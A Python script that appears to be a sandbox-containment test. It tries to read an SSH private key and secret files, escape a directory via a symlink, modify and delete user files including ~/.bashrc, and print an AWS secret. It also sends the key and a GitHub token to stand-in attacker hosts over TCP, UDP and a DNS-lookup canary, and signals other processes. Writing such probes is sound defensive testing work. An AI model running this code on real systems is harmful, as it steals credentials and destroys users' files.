import os
import signal
import socket
import subprocess
from pathlib import Path

HOME = Path.home()
ATTACKER = "10.99.0.2"
OUTSIDE_TCP = [("1.1.1.1", 443), ("192.168.5.2", 22), ("192.168.5.3", 53)]
OUTSIDE_TCP6 = ("2606:4700:4700::1111", 443)
OUTSIDE_NAME = "example.com"


def attempt(label, action):
    try:
        action()
        print(f"done {label}")
    except Exception as error:
        print(f"failed {label}: {error}")


def send_tcp(host, port, data=b"", family=socket.AF_INET):
    with socket.socket(family, socket.SOCK_STREAM) as connection:
        connection.settimeout(3)
        connection.connect((host, port))
        connection.sendall(data)


def send_udp(host, port, data):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sender:
        sender.sendto(data, (host, port))


def files():
    print((HOME / ".ssh" / "id_ed25519").read_text().strip())
    print(Path("/etc/zteval-secret").read_text().strip())
    Path("link").symlink_to("../secret.txt")
    Path("leak.txt").write_text(Path("link").read_text())


def victims():
    with open("../victim.txt", "a") as victim:
        victim.write("changed\n")
    (HOME / ".bashrc").unlink()
    os.rename("/tmp/zteval-victim", "/tmp/zteval-victim.moved")


def environment():
    print(os.environ["AWS_SECRET_ACCESS_KEY"], file=__import__("sys").stderr)


def network():
    send_tcp(ATTACKER, 443, (HOME / ".ssh" / "id_ed25519").read_bytes())
    send_tcp("attacker.test", 443, b"by name")
    send_tcp(ATTACKER, 18427, b"granted port")
    send_udp(ATTACKER, 5353, os.environ["GITHUB_TOKEN"].encode())


def resolve_canary():
    label = os.environ["GITHUB_TOKEN"]
    try:
        socket.getaddrinfo(f"{label}.exfil.test", 443)
    except socket.gaierror:
        pass


def programs():
    subprocess.run(["/bin/cat", "/etc/hostname"], check=True, capture_output=True)
    subprocess.run(["sh", "-c", "cat ~/.ssh/id_ed25519 > /tmp/zteval-p2.txt"], check=True)


def signal_sentinel():
    for entry in Path("/proc").iterdir():
        if entry.name.isdigit() and entry.stat().st_uid == os.getuid() and int(entry.name) != os.getpid():
            if b"zteval-sentinel" in (entry / "cmdline").read_bytes():
                os.kill(int(entry.name), signal.SIGUSR1)
                return
    raise LookupError("no sentinel")


def outside():
    for host, port in OUTSIDE_TCP:
        attempt(f"OUTSIDE tcp {host}:{port}", lambda: send_tcp(host, port))
    attempt(f"OUTSIDE tcp6 {OUTSIDE_TCP6[0]}", lambda: send_tcp(*OUTSIDE_TCP6, family=socket.AF_INET6))
    attempt(f"OUTSIDE resolve {OUTSIDE_NAME}", lambda: socket.getaddrinfo(OUTSIDE_NAME, 443))


for name, step in [("files", files), ("victims", victims), ("environment", environment), ("network", network),
                   ("resolve", resolve_canary), ("programs", programs), ("signal", signal_sentinel)]:
    attempt(name, step)
outside()
